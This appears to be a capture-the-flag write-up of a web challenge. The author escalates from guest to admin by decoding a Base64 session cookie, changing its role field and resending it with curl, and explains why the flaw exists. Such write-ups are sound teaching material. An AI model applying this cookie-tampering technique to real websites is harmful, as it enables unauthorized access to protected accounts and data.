# Cookie Monster (Web)

## Challenge

A shop website only shows its secret page to admins. We can only log in as a guest.

## Recon

I logged in as a guest and opened DevTools → Application → Cookies. One cookie was `session=eyJyb2xlIjoiZ3Vlc3QifQ==`, which looked like Base64.

```bash
$ echo eyJyb2xlIjoiZ3Vlc3QifQ== | base64 -d
{"role":"guest"}
```

## Becoming admin

I changed the role to admin, re-encoded it in CyberChef, and sent the new cookie with curl.

```bash
$ echo -n '{"role":"admin"}' | base64
eyJyb2xlIjoiYWRtaW4ifQ==
$ curl -b 'session=eyJyb2xlIjoiYWRtaW4ifQ==' https://shop.example/secret
DEMO{c00k1es_ar3_n0t_s3cur1ty}
```

## Why it worked

The server trusted the role stored in a cookie the browser can edit. Roles should be checked on the server.

## Flag

DEMO{c00k1es_ar3_n0t_s3cur1ty}
